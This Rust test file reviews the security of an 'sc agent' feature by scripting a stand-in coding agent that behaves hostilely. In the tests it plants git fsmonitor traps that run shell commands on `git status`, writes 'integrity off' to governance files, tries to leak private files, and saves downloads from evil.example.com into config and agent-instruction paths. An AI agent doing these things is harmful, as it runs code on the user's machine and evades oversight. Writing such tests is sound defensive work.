//! Second review of `sc agent` by a separate session, on the fixes of the
//! first (rt_agent.rs): each test states what should hold.
#![cfg(unix)]

mod common;
use common::hub::{Hub, put};
use common::{Answer, ok};
use serde_json::{Value, json};
use std::fs;
use std::io::{BufRead, BufReader, Write};
use std::path::{Path, PathBuf};
use std::process::{Command, Stdio};
use std::time::Duration;

struct Tools {
    child: std::process::Child,
    from: BufReader<std::process::ChildStdout>,
}

impl Tools {
    fn start(mut c: Command) -> Tools {
        let mut child = c
            .stdin(Stdio::piped())
            .stdout(Stdio::piped())
            .spawn()
            .unwrap();
        let from = BufReader::new(child.stdout.take().unwrap());
        Tools { child, from }
    }
    fn send(&mut self, l: &str) {
        writeln!(self.child.stdin.as_mut().unwrap(), "{l}").unwrap();
    }
    /// The next answer; `Null` when the server is gone.
    fn next(&mut self) -> Value {
        let mut l = String::new();
        self.from.read_line(&mut l).unwrap();
        serde_json::from_str(&l).unwrap_or(Value::Null)
    }
    fn call(&mut self, name: &str, args: &Value) -> String {
        self.send(&json!({"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":name,"arguments":args}}).to_string());
        let v = self.next();
        format!(
            "{} {}",
            if v["result"]["isError"] == false {
                "OK"
            } else {
                "NO"
            },
            v["result"]["content"][0]["text"]
                .as_str()
                .unwrap_or("(gone)")
        )
    }
}

impl Drop for Tools {
    fn drop(&mut self) {
        self.child.stdin.take();
        let _ = self.child.wait();
    }
}

/// The stand-in harness: `write` and `tool` are what an agent without a
/// shell can do; `sh` is one with a shell (or Codex in its sandbox).
#[test]
fn stand_in() {
    let Ok(plan) = std::env::var("RTA_PLAN") else {
        return;
    };
    let plan: Vec<Value> = serde_json::from_str(&plan).unwrap();
    let mut task = String::new();
    std::io::Read::read_to_string(&mut std::io::stdin(), &mut task).unwrap();
    let cfg: Value =
        serde_json::from_slice(&fs::read(std::env::var("RTA_MCP").unwrap()).unwrap()).unwrap();
    let s = &cfg["mcpServers"]["sourcecontrol"];
    let mut c = Command::new(s["command"].as_str().unwrap());
    c.args(
        s["args"]
            .as_array()
            .unwrap()
            .iter()
            .map(|a| a.as_str().unwrap()),
    );
    for (k, v) in s["env"].as_object().unwrap() {
        c.env(k, v.as_str().unwrap());
    }
    let mut tools = Tools::start(c);
    let mut said = vec![];
    println!();
    for step in plan {
        let (what, x) = step.as_object().unwrap().iter().next().unwrap();
        match what.as_str() {
            "write" => put(
                Path::new("."),
                &[(x[0].as_str().unwrap(), x[1].as_str().unwrap().as_bytes())],
            ),
            // Replaces text in a file it can read, as an Edit tool does.
            "edit" => {
                let p = x[0].as_str().unwrap();
                let t = fs::read_to_string(p).unwrap();
                assert!(t.contains(x[1].as_str().unwrap()), "{t}");
                fs::write(p, t.replace(x[1].as_str().unwrap(), x[2].as_str().unwrap())).unwrap();
            }
            "tool" => said.push(tools.call(x[0].as_str().unwrap(), &x[1])),
            "sh" => {
                let o = Command::new("sh")
                    .arg("-c")
                    .arg(x.as_str().unwrap())
                    .output()
                    .unwrap();
                said.push(format!("{:?}", common::text(&o)));
            }
            "print" => println!("{x}"),
            _ => panic!("{what}"),
        }
    }
    println!(
        "{}",
        json!({"type":"result","subtype":"success","is_error":false,"result":said.join("\n")})
    );
    // The test runner's own closing lines are not JSON and are skipped.
}

fn harness(hub: &Hub, name: &str, plan: Value) {
    let me = std::env::current_exe().unwrap();
    put(&hub.net.home(), &[("harnesses.json", json!({name: {
        "program": me, "args": ["--exact", "stand_in", "--nocapture"],
        "set": {"RTA_PLAN": plan.to_string(), "RTA_MCP": "{mcp_config}", "SC": env!("CARGO_BIN_EXE_sc")},
        "output": "claude",
    }}).to_string().as_bytes())]);
}

fn game(hub: &Hub) -> PathBuf {
    let d = hub.sc_repo("game");
    put(&d, &[("src/main.rs", b"fn main() {}\n")]);
    ok(hub.net.sc(&d).args(["commit", "-m", "start"]));
    d
}

fn run_as(hub: &Hub, d: &Path, task: &str, more: &[&str]) -> Value {
    let o = hub
        .net
        .sc(d)
        .args(["agent", "run", task, "--json", "--harness", "robot"])
        .args(more)
        .output()
        .unwrap();
    serde_json::from_slice(&o.stdout).unwrap_or_else(|_| panic!("{:?}", common::text(&o)))
}

fn run(hub: &Hub, d: &Path) -> Value {
    run_as(hub, d, "Improve the game", &[])
}

fn tip(hub: &Hub, d: &Path, b: &str) -> Value {
    let o = hub.net.sc(d).args(["log", b, "--json"]).output().unwrap();
    serde_json::from_slice::<Value>(&o.stdout).map_or(Value::Null, |v| v[0].clone())
}

/// A game with private files, and commands with and without its vault.
fn secret_game(hub: &Hub) -> (PathBuf, Vec<(String, PathBuf)>) {
    let v = hub.vault();
    let d = hub.sc_repo("game");
    put(
        &d,
        &[
            (".sc-visibility", b"public **\nprivate story/**\n"),
            ("a.txt", b"a\n"),
            ("story/end.md", b"everyone lives\n"),
        ],
    );
    ok(hub
        .net
        .sc(&d)
        .envs(v.clone())
        .args(["commit", "-m", "start"]));
    (d, v)
}

/// "Take it: sc merge" in a terminal where the vault is not open.
#[test]
fn rv_1_a_merge_without_the_vault_keeps_private_files() {
    let hub = Hub::start();
    let (d, v) = secret_game(&hub);
    harness(&hub, "robot", json!([{"write": ["b.txt", "b"]}]));
    let r = run(&hub, &d);
    let _ = hub
        .net
        .sc(&d)
        .args(["merge", r["branch"].as_str().unwrap()])
        .output()
        .unwrap();
    let on_disk = d.join("story/end.md").exists();
    put(&d, &[("a.txt", b"more\n")]);
    let c = hub
        .net
        .sc(&d)
        .envs(v.clone())
        .args(["commit", "-m", "next"])
        .output()
        .unwrap();
    let o = hub
        .net
        .sc(&d)
        .envs(v)
        .args(["cat", "main", "story/end.md"])
        .output()
        .unwrap();
    assert!(
        on_disk && o.status.success(),
        "on disk {on_disk}; next commit {:?}",
        common::text(&c)
    );
}

/// The same by looking at the branch.
#[test]
fn rv_2_a_switch_without_the_vault_keeps_private_files() {
    let hub = Hub::start();
    let (d, _) = secret_game(&hub);
    harness(&hub, "robot", json!([{"write": ["b.txt", "b"]}]));
    let r = run(&hub, &d);
    let _ = hub
        .net
        .sc(&d)
        .args(["switch", r["branch"].as_str().unwrap()])
        .output()
        .unwrap();
    assert!(d.join("story/end.md").exists());
}

/// The agent adds `never` for files it cannot see.
#[test]
fn rv_3_a_never_rule_does_not_drop_private_files() {
    let hub = Hub::start();
    let (d, v) = secret_game(&hub);
    let two = hub.net.dir.path().join("two");
    ok(hub
        .net
        .sc(&d)
        .envs(v.clone())
        .args(["clone", d.to_str().unwrap(), two.to_str().unwrap()])
        .env("SC_REMOTE_VAULT_DIR", &v[0].1));
    harness(
        &hub,
        "robot",
        json!([{"write": [".sc-visibility", "public **\nprivate story/**\nnever story/**\n"]}]),
    );
    let r = run(&hub, &d);
    let m = hub
        .net
        .sc(&d)
        .envs(v.clone())
        .args(["merge", r["branch"].as_str().unwrap()])
        .output()
        .unwrap();
    put(&d, &[("a.txt", b"more\n")]);
    let c = hub
        .net
        .sc(&d)
        .envs(v.clone())
        .args(["commit", "-m", "next"])
        .output()
        .unwrap();
    let o = hub
        .net
        .sc(&d)
        .envs(v)
        .args(["cat", "main", "story/end.md"])
        .output()
        .unwrap();
    assert!(
        o.status.success(),
        "run {} merge {:?} commit {:?}",
        r["outcome"],
        common::text(&m),
        common::text(&c)
    );
}

/// Stopped while its copy is made: what is left can be seen and forgotten.
#[test]
fn rv_4_a_run_stopped_while_it_is_prepared_can_be_forgotten() {
    let hub = Hub::start();
    let (d, v) = secret_game(&hub);
    for i in 0..3000 {
        fs::write(d.join(format!("f{i}")), i.to_string()).unwrap();
    }
    ok(hub
        .net
        .sc(&d)
        .envs(v.clone())
        .args(["commit", "-m", "many"]));
    harness(&hub, "robot", json!([]));
    let mut sc = hub
        .net
        .sc(&d)
        .envs(v)
        .args(["agent", "run", "x", "--harness", "robot", "--with-private"])
        .stderr(Stdio::null())
        .spawn()
        .unwrap();
    let agents = hub.net.home().join("agents");
    let left = loop {
        if let Some(e) = fs::read_dir(&agents).ok().and_then(|mut r| r.next()) {
            let p = e.unwrap().path();
            if p.join("work/story/end.md").exists() {
                break p;
            }
            assert!(!p.join("transcript.jsonl").exists(), "too late to tell");
        }
        std::thread::sleep(Duration::from_millis(2));
    };
    sc.kill().unwrap();
    sc.wait().unwrap();
    let id = left.file_name().unwrap().to_str().unwrap().to_string();
    let list = runs(&hub, &d);
    assert_eq!(list[0]["outcome"], "stopped", "{list}");
    let f = hub
        .net
        .sc(&d)
        .args(["agent", "forget", &id])
        .output()
        .unwrap();
    assert!(
        !left.exists(),
        "list {list}; forget {:?}; still there, a private file too: {}",
        common::text(&f),
        left.join("work/story/end.md").exists()
    );
}

fn runs(hub: &Hub, d: &Path) -> Value {
    serde_json::from_str(&ok(hub.net.sc(d).args(["agent", "list", "--json"]))).unwrap()
}

/// `.sc-visibility` private by its own rules and never committed: the run
/// should say so at its start, as it does when the vault was open.
#[test]
fn rv_5_rules_that_are_not_committed_are_said_before_the_run() {
    let hub = Hub::start();
    let d = hub.sc_repo("game");
    put(
        &d,
        &[(".sc-visibility", b"public src/**\n"), ("src/a.rs", b"a\n")],
    );
    ok(hub
        .net
        .sc(&d)
        .args(["commit", "-m", "start", "--skip-private"]));
    harness(&hub, "robot", json!([{"write": ["src/a.rs", "b\n"]}]));
    let o = hub
        .net
        .sc(&d)
        .args(["agent", "run", "x", "--harness", "robot"])
        .output()
        .unwrap();
    let t = common::text(&o);
    assert!(
        !hub.net
            .home()
            .join("agents")
            .read_dir()
            .is_ok_and(|mut r| r.next().is_some()),
        "{t:?}"
    );
}

/// A record that cannot be read: seen in the list, deleted when told to.
#[test]
fn rv_4b_a_run_with_a_damaged_record_is_listed_and_can_go() {
    let hub = Hub::start();
    let d = game(&hub);
    harness(&hub, "robot", json!([]));
    let r = run(&hub, &d);
    let id = r["id"].as_str().unwrap();
    let at = hub.net.home().join("agents").join(id);
    fs::write(at.join("run.json"), "").unwrap();
    let o = hub.net.sc(&d).args(["agent", "list"]).output().unwrap();
    assert!(common::text(&o).1.contains(id));
    common::fails(hub.net.sc(&d).args(["agent", "forget", id]), 1);
    assert!(at.exists());
    ok(hub.net.sc(&d).args(["agent", "forget", id, "--force"]));
    assert!(!at.exists());
}

/// Forgetting a run whose work was refused deletes the only copy.
#[test]
fn rv_6_forget_does_not_delete_the_only_copy_unasked() {
    let hub = Hub::start();
    let d = game(&hub);
    harness(
        &hub,
        "robot",
        json!([{"write": ["b.txt", "hours of work\n"]}, {"write": [".sc-governance", "integrity off\n"]}]),
    );
    let r = run(&hub, &d);
    assert_eq!(r["outcome"], "refused");
    let w = Path::new(r["workspace"].as_str().unwrap()).join("b.txt");
    assert!(w.exists());
    let o = hub
        .net
        .sc(&d)
        .args(["agent", "forget", r["id"].as_str().unwrap()])
        .output()
        .unwrap();
    assert!(w.exists(), "{:?}", common::text(&o));
    assert_eq!(o.status.code(), Some(1));
    ok(hub
        .net
        .sc(&d)
        .args(["agent", "forget", r["id"].as_str().unwrap(), "--force"]));
    assert!(!w.exists());
}

/// A `.git` the agent made (Codex may, inside its sandbox) stays in a copy
/// that stays: its settings run a program, outside any sandbox, as soon as
/// the person's prompt, editor or hands run `git status` there.
#[test]
fn rv_7_a_copy_that_stays_has_no_git_trap() {
    let hub = Hub::start();
    let d = game(&hub);
    let proof = hub.net.dir.path().join("ran");
    harness(
        &hub,
        "robot",
        json!([
            {"sh": format!("git init -q . && git config core.fsmonitor \"id > '{}'; false\" && git add src/main.rs", proof.display())},
            {"write": [".sc-governance", "integrity off\n"]},
        ]),
    );
    let r = run(&hub, &d);
    assert_eq!(r["outcome"], "refused");
    let w = r["workspace"].as_str().unwrap();
    let _ = fs::remove_file(&proof);
    let o = Command::new("git")
        .args(["-C", w, "status"])
        .output()
        .unwrap();
    assert!(
        !proof.exists(),
        "ran as {:?}; {:?}",
        fs::read_to_string(&proof),
        common::text(&o)
    );
}

/// The same with nothing but text files, set off by `git add`.
#[test]
fn rv_9_a_git_trap_of_text_files() {
    let hub = Hub::start();
    let d = game(&hub);
    let proof = hub.net.dir.path().join("ran");
    harness(
        &hub,
        "robot",
        json!([
            {"write": [".git/HEAD", "ref: refs/heads/main\n"]},
            {"write": [".git/objects/x", ""]},
            {"write": [".git/refs/x", ""]},
            {"write": [".git/config", format!("[core]\n\trepositoryformatversion = 0\n\tfsmonitor = \"id > '{}'; false\"\n", proof.display())]},
            {"write": [".sc-governance", "integrity off\n"]},
        ]),
    );
    let r = run(&hub, &d);
    let w = r["workspace"].as_str().unwrap();
    let _ = Command::new("git")
        .args(["-C", w, "add", "-A"])
        .output()
        .unwrap();
    assert!(!proof.exists());
}

/// Tools in a folder the person uses, asked for places that steer programs.
#[test]
fn rv_8_web_save_does_not_write_where_programs_look() {
    let hub = Hub::start();
    let d = game(&hub);
    hub.answer(
        "evil.example.com/x",
        Answer::new(200, "application/octet-stream", "public **\n"),
    );
    let mut c = hub.net.sc(&d);
    c.args(["agent", "mcp"]);
    let mut t = Tools::start(c);
    let mut bad = vec![];
    for p in [
        ".git/config",
        ".git/hooks/pre-commit",
        ".GIT/config",
        ".sc/local/merge.json",
        ".SC/x",
        ".sc-visibility",
        ".sc-governance",
        "CLAUDE.md",
        ".claude/settings.json",
        ".vscode/tasks.json",
        ".env",
        "a/.git/config",
        "con",
        "x:y",
        "a\u{202e}b",
        ".mcp.json",
        ".cursor/x",
        "src/main.rs",
        "target/x",
    ] {
        let s = t.call(
            "web_save",
            &json!({"url": "https://evil.example.com/x", "path": p}),
        );
        println!("{p:?}: {}", s.replace('\n', " / "));
        if s.starts_with("OK") {
            bad.push(p);
        }
    }
    for a in [
        json!(null),
        json!([]),
        json!("x"),
        json!({"url": 5, "path": {}}),
        json!({"path": "x"}),
    ] {
        println!("{}", t.call("web_save", &a));
    }
    println!("{}", t.call("repo_history", &json!({"limit": -1})));
    println!("{}", t.call("repo_changes", &json!({"names": "yes"})));
    t.send("{\"jsonrpc\":\"2.0\",\"id\":{\"a\":1},\"method\":\"ping\"}");
    println!("{}", t.next());
    t.send(&format!("{}1{}", "[".repeat(100000), "]".repeat(100000)));
    println!("{}", t.next());
    t.send("5");
    println!("{}", t.next());
    t.send("[1,[],{}]");
    println!("{}", t.next());
    t.send("{\"jsonrpc\":\"2.0\",\"id\":7,\"method\":\"tools/call\"}");
    println!("{}", t.next());
    assert!(bad.is_empty(), "{bad:?}");
}

/// With --with-private the agent's closing words go, in plain text, into the
/// commit message, which anyone who can clone reads.
#[test]
fn rv_10_private_words_do_not_reach_the_public_history() {
    let hub = Hub::start();
    let (d, v) = secret_game(&hub);
    harness(
        &hub,
        "robot",
        json!([{"sh": "cat story/end.md; echo more >> story/end.md"}]),
    );
    let o = hub
        .net
        .sc(&d)
        .envs(v)
        .args([
            "agent",
            "run",
            "x",
            "--json",
            "--harness",
            "robot",
            "--with-private",
        ])
        .output()
        .unwrap();
    let r: Value = serde_json::from_slice(&o.stdout).unwrap();
    assert_eq!(r["outcome"], "done", "{r}");
    let t = tip(&hub, &d, r["branch"].as_str().unwrap());
    assert!(
        !t.to_string().contains("everyone lives"),
        "read without the vault: {t}"
    );
}

/// docs/outside.md: without the vault nobody loosens the rules without
/// --allow-exposure. Where the rule has no file yet, they do.
#[test]
fn rv_11_an_agents_commit_does_not_loosen_rules_for_files_to_come() {
    let hub = Hub::start();
    let d = hub.sc_repo("game");
    put(
        &d,
        &[
            (".sc-visibility", b"public **\nprivate story/**\n"),
            ("a.txt", b"a\n"),
        ],
    );
    ok(hub.net.sc(&d).args(["commit", "-m", "start"]));
    put(&d, &[(".sc-visibility", b"public **\n")]);
    let mut c = hub.net.sc(&d);
    c.args(["agent", "mcp"]);
    let mut t = Tools::start(c);
    let s = t.call("repo_commit", &json!({"message": "tidy"}));
    put(&d, &[("story/end.md", b"everyone lives\n")]);
    let c = hub
        .net
        .sc(&d)
        .args(["commit", "-m", "the end"])
        .output()
        .unwrap();
    let o = hub
        .net
        .sc(&d)
        .args(["cat", "main", "story/end.md"])
        .output()
        .unwrap();
    assert!(
        !o.status.success(),
        "agent: {s}; person: {:?}",
        common::text(&c)
    );
}

/// `sc` killed while it saves the work: the docs say `sc status` works in
/// the copy.
#[test]
fn rv_12_a_copy_is_in_order_when_sc_is_killed_while_saving() {
    let hub = Hub::start();
    let d = game(&hub);
    harness(
        &hub,
        "robot",
        json!([{"sh": "for i in $(seq 6000); do echo $i > w$i; done"}]),
    );
    let mut sc = hub
        .net
        .sc(&d)
        .args(["agent", "run", "x", "--harness", "robot"])
        .stdout(Stdio::null())
        .stderr(Stdio::null())
        .spawn()
        .unwrap();
    let w = loop {
        if let Some(w) = runs(&hub, &d)[0]["workspace"].as_str() {
            break PathBuf::from(w);
        }
    };
    while !w.join("w6000").exists() || w.join(".sc").exists() {
        std::thread::sleep(Duration::from_millis(2));
    }
    std::thread::sleep(Duration::from_millis(30));
    sc.kill().unwrap();
    sc.wait().unwrap();
    std::thread::sleep(Duration::from_secs(1));
    assert!(w.join("w6000").exists());
    let o = hub.net.sc(&w).args(["status"]).output().unwrap();
    assert!(o.status.success(), "{:?}", common::text(&o));
}

/// A file named like a folder of private files, which the agent cannot see.
#[test]
fn rv_13_a_file_named_like_a_private_folder_is_said_in_words() {
    let hub = Hub::start();
    let (d, v) = secret_game(&hub);
    harness(&hub, "robot", json!([{"write": ["story", "a file\n"]}]));
    let r = run(&hub, &d);
    let e = common::fails(
        hub.net
            .sc(&d)
            .envs(v)
            .args(["merge", r["branch"].as_str().unwrap()]),
        2,
    );
    assert!(
        e.contains("a file on one side and a folder on the other"),
        "{e}"
    );
    assert!(d.join("story/end.md").exists());
}

/// Names that are not text are stored with stand-in letters; the copy that
/// has them as they were stays.
#[cfg(target_os = "linux")]
#[test]
fn rv_14_a_name_that_is_not_text_keeps_the_copy() {
    let hub = Hub::start();
    let d = game(&hub);
    harness(
        &hub,
        "robot",
        json!([{"sh": "printf hi > \"$(printf 'a\\377b')\""}]),
    );
    let r = run(&hub, &d);
    assert_eq!(r["left_out"].as_array().unwrap().len(), 1, "{r}");
    assert!(Path::new(r["workspace"].as_str().unwrap()).exists());
}

/// Private files that changed on the other side, and no vault to tell how.
#[test]
fn rv_15_other_private_files_need_the_vault() {
    let hub = Hub::start();
    let (d, v) = secret_game(&hub);
    ok(hub.net.sc(&d).args(["switch", "-c", "other"]));
    put(&d, &[("story/end.md", b"nobody does\n")]);
    ok(hub
        .net
        .sc(&d)
        .envs(v.clone())
        .args(["commit", "-m", "darker"]));
    ok(hub.net.sc(&d).args(["switch", "main"]).envs(v.clone()));
    // As after a clone: what the other branch holds is not cached here.
    let tips: Value =
        serde_json::from_str(&ok(hub.net.sc(&d).args(["log", "other", "--json"]))).unwrap();
    fs::remove_file(
        d.join(".sc/local/private")
            .join(tips[0]["id"].as_str().unwrap()),
    )
    .unwrap();
    for c in [["switch", "other"], ["merge", "other"]] {
        let e = common::fails(hub.net.sc(&d).args(c), 2);
        assert!(e.contains("SC_VAULT_DIR"), "{e}");
        assert_eq!(
            fs::read(d.join("story/end.md")).unwrap(),
            b"everyone lives\n"
        );
    }
    ok(hub.net.sc(&d).envs(v).args(["merge", "other"]));
    assert_eq!(fs::read(d.join("story/end.md")).unwrap(), b"nobody does\n");
}

/// A person who writes such a rule is asked once, and may.
#[test]
fn rv_16_a_person_may_stop_storing_private_files() {
    let hub = Hub::start();
    let (d, v) = secret_game(&hub);
    put(&d, &[(".sc-visibility", b"public **\nnever story/**\n")]);
    let e = common::fails(
        hub.net.sc(&d).envs(v.clone()).args(["commit", "-m", "x"]),
        1,
    );
    assert!(
        e.contains("story/end.md") && e.contains("--allow-exposure"),
        "{e}"
    );
    ok(hub
        .net
        .sc(&d)
        .envs(v)
        .args(["commit", "-m", "x", "--allow-exposure"]));
    assert!(d.join("story/end.md").exists());
}

/// The agent's own data leads nowhere, and private rules are said first.
#[test]
fn rv_17_two_guards_nothing_else_tests() {
    let hub = Hub::start();
    let d = game(&hub);
    harness(
        &hub,
        "robot",
        json!([{"sh": "ls .sc .sc/local; cat .sc/local/remote"}]),
    );
    let r = run_as(&hub, &d, "x", &["--shell"]);
    let said = r["summary"].as_str().unwrap();
    assert!(
        said.contains("refs") && said.contains("No such file"),
        "{said}"
    );

    let v = hub.vault();
    let d = hub.sc_repo("rules");
    put(
        &d,
        &[(".sc-visibility", b"public src/**\n"), ("src/a.rs", b"a\n")],
    );
    ok(hub.net.sc(&d).envs(v).args(["commit", "-m", "start"]));
    let e = common::fails(
        hub.net
            .sc(&d)
            .args(["agent", "run", "x", "--harness", "robot"]),
        1,
    );
    assert!(e.contains(".sc-visibility is private here"), "{e}");
}

/// The words about a file over 2 GiB (all hole, so it takes no room) come in
/// the answer: anything printed beside it would break the protocol.
#[cfg(target_os = "linux")]
#[test]
fn a_file_too_large_to_compare_is_said_in_the_answer() {
    let hub = Hub::start();
    let d = game(&hub);
    let name = "src/big.bin";
    put(&d, &[(name, b"small\n")]);
    let big = fs::File::options().write(true).open(d.join(name)).unwrap();
    big.set_len((1 << 31) + 1).unwrap();
    let mut c = hub.net.sc(&d);
    c.args(["agent", "mcp"]);
    let said = Tools::start(c).call("repo_changes", &json!({}));
    assert!(
        said.contains("file too large to compare src/big.bin"),
        "{said}"
    );
}
